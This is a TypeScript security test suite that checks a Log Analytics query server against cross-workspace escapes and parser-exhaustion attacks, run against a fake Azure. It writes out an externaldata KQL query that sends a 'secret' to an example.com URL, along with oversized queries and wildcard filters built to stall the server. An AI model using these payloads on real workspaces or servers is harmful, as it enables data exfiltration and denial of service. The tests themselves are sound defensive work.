import assert from 'node:assert/strict';
import { after, before, describe, it } from 'node:test';
import { type FakeAzure, memberIdOf, startFakeAzure } from '../helpers/azure.ts';
import {
    spellingsReadDifferently,
    textsReadAgainAndAgain,
    waysOutOnlyTheParserSees,
    waysOutWithoutSuchACall,
} from '../helpers/kql-attacks.ts';
import { type Carried, startPeriscope, type TestPeriscope, watchHealth } from '../helpers/periscope.ts';
import { ALPHA, anotherWorkspace, BETA, FIXED_WORKSPACE_ID } from '../helpers/workspaces.ts';

/**
 * The whole server over http against a stand-in for Azure (`helpers/azure.ts`), which records every query it is
 * sent. The attack: reach a workspace a call may not name, in a spelling the guard might take for something else.
 * What counts is what arrives at the query API.
 */

const sources = (azure: FakeAzure): Record<string, string> => {
    const env: Record<string, string> = { PERISCOPE_SOURCE_N: '3' };
    const add = (index: number, keys: Record<string, string>): void => {
        for (const [key, value] of Object.entries(keys)) env[`PERISCOPE_SOURCE_${index}_${key}`] = value;
    };
    const fixed = { TYPE: 'loganalytics', WORKSPACE_ID: FIXED_WORKSPACE_ID, ENDPOINT: azure.url };
    add(0, { NAME: 'confined-logs', ...fixed, ALLOW_CROSS_RESOURCE: 'false' });
    add(1, { NAME: 'fixed-logs', ...fixed });
    add(2, {
        NAME: 'all-logs',
        TYPE: 'loganalytics',
        DISCOVER: 'true',
        DISCOVER_ENDPOINT: azure.url,
        ENDPOINT: azure.url,
    });
    return env;
};

describe('log analytics queries that try to leave their workspace', () => {
    let azure: FakeAzure;
    let periscope: TestPeriscope;

    before(async () => {
        azure = await startFakeAzure([ALPHA, BETA]);
        periscope = await startPeriscope(sources(azure));
    });

    after(async () => {
        await periscope.close();
        await periscope.context.registry.closeAll();
        await azure.close();
    });

    /** A group that covers the fixed workspace and alpha, and not beta. */
    const ops: Carried = {
        value: {
            version: 1,
            groups: [
                {
                    name: 'ops',
                    description: '',
                    entries: [{ source: 'fixed-logs' }, { source: 'all-logs', members: [memberIdOf(ALPHA)] }],
                },
            ],
        },
    };
    const plain = (workspaceId: string): string => `union AppTraces, workspace("${workspaceId}").AppTraces`;
    /** Every spelling and every construct a review found to get past a guard. */
    const attacksOn = (workspaceId: string): [string, string][] => [
        ...spellingsReadDifferently(workspaceId),
        ...waysOutWithoutSuchACall(workspaceId),
        ...waysOutOnlyTheParserSees(workspaceId),
    ];
    const EXTERNAL = 'externaldata(a:string)["https://example.com/x.csv?d=secret"]';
    const sentTo = (workspaceId: string) => azure.queries.filter((sent) => sent.query.includes(workspaceId));
    /** Starts a query and waits for its end; answers with the code of the refusal, or with nothing. */
    const outcome = async (tool: string, args: Record<string, unknown>, carried?: Carried) => {
        const answer = await periscope.call(tool, args, carried);
        if (answer.isError) return (answer.body.error as { code: string }).code;
        await periscope.ended(answer.body.resultId as string, carried);
        return undefined;
    };

    it('do not get out of a source with ALLOW_CROSS_RESOURCE=false, in any spelling', async () => {
        assert.equal(await outcome('confined-logs', { query: 'AppTraces | take 1' }), undefined);
        const sent = azure.queries.length;
        assert.equal(await outcome('confined-logs', { query: plain(BETA.workspaceId) }), 'query_rejected');
        for (const [what, query] of attacksOn(BETA.workspaceId)) {
            assert.equal(await outcome('confined-logs', { query }), 'query_rejected', what);
        }
        // nothing but the first query arrived
        assert.equal(azure.queries.length, sent);
        assert.deepEqual(sentTo(BETA.workspaceId), []);
    });

    it('do not get out of the group they came through, in any spelling', async () => {
        // within the group a query may name the other workspace, and it arrives
        assert.equal(await outcome('ops', { source: 'fixed-logs', query: plain(ALPHA.workspaceId) }, ops), undefined);
        assert.equal(sentTo(ALPHA.workspaceId).length, 1);
        const sent = azure.queries.length;
        for (const source of ['fixed-logs', 'all-logs/alpha']) {
            assert.equal(await outcome('ops', { source, query: plain(BETA.workspaceId) }, ops), 'query_rejected');
            for (const [what, query] of attacksOn(BETA.workspaceId)) {
                assert.equal(await outcome('ops', { source, query }, ops), 'query_rejected', `${source}: ${what}`);
            }
        }
        assert.equal(azure.queries.length, sent);
        assert.deepEqual(sentTo(BETA.workspaceId), []);
    });

    it('leave a result no group answers for, where nothing limited the query', async () => {
        // without a configuration the source's own setting decides: the query runs as it always did
        const [what, query] = spellingsReadDifferently(BETA.workspaceId)[0] ?? [];
        assert.ok(what && query);
        const started = await periscope.call('fixed-logs', { query });
        assert.equal(started.isError, false, what);
        const resultId = started.body.resultId as string;
        await periscope.ended(resultId);
        assert.equal(sentTo(BETA.workspaceId).length, 1);
        // what it named could not be told, so it counts as reaching anywhere: the group does not cover the result
        for (const tool of ['get_result', 'read_result', 'cancel_query']) {
            const answer = await periscope.call(tool, { resultId }, ops);
            assert.equal((answer.body.error as { code: string }).code, 'not_found', tool);
        }
        assert.equal((await periscope.call('get_result', { resultId })).isError, false);
    });

    it('leave a result no group answers for, where a query went out without naming a workspace', async () => {
        // nothing limits the source, so the query runs; that it names no workspace does not make it one that stays
        const started = await periscope.call('fixed-logs', { query: EXTERNAL });
        assert.equal(started.isError, false);
        const resultId = started.body.resultId as string;
        await periscope.ended(resultId);
        assert.equal(azure.queries.filter((sent) => sent.query === EXTERNAL).length, 1);
        const { manifest } = await periscope.context.service.snapshot(resultId);
        assert.equal(manifest.scope?.named, 'unrestricted');
        for (const tool of ['get_result', 'read_result', 'cancel_query']) {
            const answer = await periscope.call(tool, { resultId }, ops);
            assert.equal((answer.body.error as { code: string }).code, 'not_found', tool);
        }
        // through the group the same query is not started at all
        assert.equal(await outcome('ops', { source: 'fixed-logs', query: EXTERNAL }, ops), 'query_rejected');
        assert.equal(azure.queries.filter((sent) => sent.query === EXTERNAL).length, 1);
    });
});

describe('log analytics queries that cost the parser much', () => {
    let azure: FakeAzure;
    let periscope: TestPeriscope;
    /** How many queries one caller may have going in the test server (`helpers/results.ts`). */
    const PLACES = 8;
    /** Passes every check, and takes the parser a few hundred milliseconds. */
    const heavy = (mark: number): string => `AppTraces | where ${'a == 1 and '.repeat(2500)}a == ${mark}`;

    before(async () => {
        azure = await startFakeAzure([ALPHA, BETA]);
        periscope = await startPeriscope(sources(azure));
    });

    after(async () => {
        await periscope.close();
        await periscope.context.registry.closeAll();
        await azure.close();
    });

    /** The queries the calls below started: each holds one of the caller's places until it has ended. */
    const going: string[] = [];

    /** The outcome of each call of a tool in the answers to one body: the code of its refusal, or that it started. */
    const outcomesOf = async (body: unknown): Promise<{ status: number; outcomes: string[]; messages: string[] }> => {
        const response = await fetch(periscope.url, {
            method: 'POST',
            headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
            body: JSON.stringify(body),
        });
        const text = await response.text();
        const answers: unknown[] = (response.headers.get('content-type') ?? '').includes('text/event-stream')
            ? text
                  .split('\n')
                  .filter((line) => line.startsWith('data:'))
                  .map((line) => JSON.parse(line.slice('data:'.length)))
            : [JSON.parse(text)];
        const read = answers.flat().map((answer) => {
            const { result } = answer as { result?: { content?: { text?: string }[] } };
            return JSON.parse(result?.content?.[0]?.text ?? '{}') as {
                resultId?: string;
                error?: { code: string; message: string };
            };
        });
        going.push(...read.flatMap(({ resultId }) => resultId ?? []));
        return {
            status: response.status,
            outcomes: read.map(({ resultId, error }) => error?.code ?? (resultId ? 'started' : 'nothing')),
            messages: read.map(({ error }) => error?.message ?? ''),
        };
    };

    const callOf = (id: number, query: string) => ({
        jsonrpc: '2.0',
        id,
        method: 'tools/call',
        params: { name: 'confined-logs', arguments: { query } },
    });

    const count = (outcomes: string[], outcome: string): number => outcomes.filter((one) => one === outcome).length;

    /**
     * Waits until none of the caller's queries is going any more: every one that was started has ended. A probe alone
     * would show only that one place is free.
     */
    const settled = async (): Promise<void> => {
        await Promise.all(going.splice(0).map((resultId) => periscope.ended(resultId)));
        for (;;) {
            const probe = await periscope.call('confined-logs', { query: 'AppTraces | take 1' });
            if (!probe.isError) return void (await periscope.ended(probe.body.resultId as string));
            await new Promise((resolve) => setTimeout(resolve, 50));
        }
    };

    it('keep the server answering, and one caller gets no more checks than queries', async () => {
        await settled();
        const health = watchHealth(periscope.url);
        const started = performance.now();
        const answers = await Promise.all(
            Array.from({ length: 20 }, (_, index) => outcomesOf(callOf(index + 10, heavy(index))))
        );
        const took = performance.now() - started;
        const slowest = await health.stop();
        const outcomes = answers.flatMap((answer) => answer.outcomes);
        // the caller's places were taken before the queries were checked: the others were turned away at once
        assert.equal(count(outcomes, 'started'), PLACES, outcomes.join());
        assert.equal(count(outcomes, 'limit_exceeded'), 20 - PLACES, outcomes.join());
        assert.ok(took > 500, `the parser had work for ${Math.round(took)} ms`);
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });

    it('keep the server answering when they come in one body', async () => {
        await settled();
        const health = watchHealth(periscope.url);
        const { status, outcomes } = await outcomesOf(
            Array.from({ length: 12 }, (_, index) => callOf(index + 100, heavy(index + 100)))
        );
        const slowest = await health.stop();
        assert.equal(status, 200);
        assert.equal(count(outcomes, 'started'), PLACES, outcomes.join());
        assert.equal(count(outcomes, 'limit_exceeded'), 12 - PLACES, outcomes.join());
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });

    it('keep the server answering when their text is made to be read again and again', async () => {
        await settled();
        const texts = textsReadAgainAndAgain(90_000).map(([, kql]) => kql);
        const health = watchHealth(periscope.url);
        // one body, close to the largest the server takes
        const { status, outcomes } = await outcomesOf(
            Array.from({ length: 9 }, (_, index) => callOf(index + 300, texts[index % texts.length] ?? ''))
        );
        const slowest = await health.stop();
        assert.equal(status, 200);
        assert.equal(count(outcomes, 'started'), PLACES, outcomes.join());
        assert.equal(count(outcomes, 'limit_exceeded'), 9 - PLACES, outcomes.join());
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });

    it('keep the server answering when the result is too large and the text is read to see whether it can be split', async (test) => {
        await settled();
        azure.resultsTooLarge = true;
        test.after(() => {
            azure.resultsTooLarge = false;
        });
        // made to cost a reader of strings much, and as long as a query may be
        const textOf = (chars: number): string => `SecurityEvent // ${'\\"'.repeat((chars - 17) / 2)}`;
        const health = watchHealth(periscope.url);
        // a longer one is not read at all, by a source that nothing confines either, and nothing of it is sent
        const sentBefore = azure.queries.length;
        for (const source of ['confined-logs', 'fixed-logs']) {
            const refused = await periscope.call(source, { query: textOf(300_017) });
            assert.equal(refused.isError, true, source);
            assert.deepEqual(refused.body.error, {
                code: 'query_rejected',
                message: 'The query is 300017 characters long; a query may have at most 100000 characters',
            });
        }
        assert.equal(azure.queries.length, sentBefore);
        for (const [source, chars] of [
            ['confined-logs', 98_017],
            ['fixed-logs', 99_999],
        ] as const) {
            const sent = azure.queries.length;
            const started = await periscope.call(source, { query: textOf(chars) });
            assert.equal(started.isError, false, source);
            const resultId = started.body.resultId as string;
            assert.equal(await periscope.ended(resultId), 'failed', source);
            const { manifest } = await periscope.context.service.snapshot(resultId);
            assert.equal(manifest.error?.code, 'too_large', source);
            // the window was halved again and again, down to the depth at which the query is given up
            assert.equal(azure.queries.length - sent, 9, source);
        }
        const slowest = await health.stop();
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });

    it('are given up where the parser does not get through them in time, and the next query is read as ever', async () => {
        await settled();
        const sent = azure.queries.length;
        const health = watchHealth(periscope.url);
        const endless = `AppTraces | where a in (${'1,'.repeat(49_000)}1)`;
        const { outcomes, messages } = await outcomesOf(callOf(200, endless));
        const slowest = await health.stop();
        assert.deepEqual(outcomes, ['query_rejected']);
        assert.match(messages[0] ?? '', /too long to check/);
        assert.equal(azure.queries.length, sent);
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
        await settled();
        assert.equal(azure.queries.length, sent + 1);
    });

    it('are refused where one body holds more than a hundred requests', async () => {
        await settled();
        const body = Array.from({ length: 101 }, (_, index) => callOf(index + 1000, 'AppTraces | take 1'));
        const sent = azure.queries.length;
        const response = await fetch(periscope.url, {
            method: 'POST',
            headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
            body: JSON.stringify(body),
        });
        assert.equal(response.status, 400);
        await response.arrayBuffer();
        assert.equal(azure.queries.length, sent);
    });
});

describe('lists of members held against a filter that costs much', () => {
    let shortNames: FakeAzure;
    let longNames: FakeAzure;
    let periscope: TestPeriscope;

    /** As many workspaces as a source lists, each with a name of that length. */
    const workspaces = (nameLength: number) =>
        Array.from({ length: 1000 }, (_, index) =>
            anotherWorkspace(`workspace-production-${index}`.padEnd(nameLength, 'a'), 200_000 + index)
        );

    before(async () => {
        shortNames = await startFakeAzure(workspaces(40));
        longNames = await startFakeAzure(workspaces(100));
        const discovering = (name: string, azure: FakeAzure): Record<string, string> => ({
            NAME: name,
            TYPE: 'loganalytics',
            DISCOVER: 'true',
            DISCOVER_ENDPOINT: azure.url,
            ENDPOINT: azure.url,
        });
        const env: Record<string, string> = { PERISCOPE_SOURCE_N: '2' };
        const sources = [discovering('short-names', shortNames), discovering('long-names', longNames)];
        for (const [index, source] of sources.entries()) {
            for (const [key, value] of Object.entries(source)) env[`PERISCOPE_SOURCE_${index}_${key}`] = value;
        }
        periscope = await startPeriscope(env);
    });

    after(async () => {
        await periscope.close();
        await periscope.context.registry.closeAll();
        await shortNames.close();
        await longNames.close();
    });

    /** Asks for the members of a source that many times in one body; answers with the names each call was given. */
    const listed = async (source: string, filter: string | undefined, calls: number): Promise<string[][]> => {
        const body = Array.from({ length: calls }, (_, index) => ({
            jsonrpc: '2.0',
            id: index + 1,
            method: 'tools/call',
            params: { name: source, arguments: filter === undefined ? {} : { filter } },
        }));
        const response = await fetch(periscope.url, {
            method: 'POST',
            headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
            body: JSON.stringify(body),
        });
        assert.equal(response.status, 200);
        const text = await response.text();
        const answers: unknown[] = (response.headers.get('content-type') ?? '').includes('text/event-stream')
            ? text
                  .split('\n')
                  .filter((line) => line.startsWith('data:'))
                  .map((line) => JSON.parse(line.slice('data:'.length)))
            : [JSON.parse(text)];
        return answers.flat().map((answer) => {
            const { result } = answer as { result?: { content?: { text?: string }[] } };
            const { members, error } = JSON.parse(result?.content?.[0]?.text ?? '{}') as {
                members?: { member: string }[];
                error?: { code: string; message: string };
            };
            assert.equal(error, undefined);
            assert.ok(members);
            return members.map(({ member }) => member);
        });
    };

    it('are a hundred in one body, each through stars of the longest length, and the server goes on answering', async () => {
        const [all] = await listed('short-names', undefined, 1);
        assert.equal(all?.length, 1000);
        const expected = all.filter((name) => name.includes('7a'));
        assert.equal(expected.length, 100);
        const filter = `${'*'.repeat(2047)}7A${'*'.repeat(2047)}`;
        const health = watchHealth(periscope.url);
        const started = performance.now();
        const lists = await listed('short-names', filter, 100);
        const took = performance.now() - started;
        const slowest = await health.stop();
        // the same names in the same order as without the stars
        assert.equal(lists.length, 100);
        for (const list of lists) assert.deepEqual(list, expected);
        // every star was a position of its own before: 0.8 s for one list, and the thread was held for all hundred
        assert.ok(took < 5000, `the lists took ${Math.round(took)} ms`);
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });

    it('give way to other requests where the filter costs what a filter can cost', async () => {
        const [all] = await listed('long-names', undefined, 1);
        assert.equal(all?.length, 1000);
        // nothing here can be made simpler, and every name is read to its end: 78 times the letter, anywhere
        const filter = '*a'.repeat(78);
        const expected = all.filter((name) => name.split('a').length > 78);
        assert.equal(expected.length, 100);
        const health = watchHealth(periscope.url);
        const started = performance.now();
        const lists = await listed('long-names', filter, 40);
        const took = performance.now() - started;
        const slowest = await health.stop();
        assert.equal(lists.length, 40);
        for (const list of lists) assert.deepEqual(list, expected);
        // the names took their time, and that time was not taken in one piece
        assert.ok(took > 1000, `the filter had work for ${Math.round(took)} ms`);
        assert.ok(slowest < 500, `/healthz took ${Math.round(slowest)} ms`);
    });
});
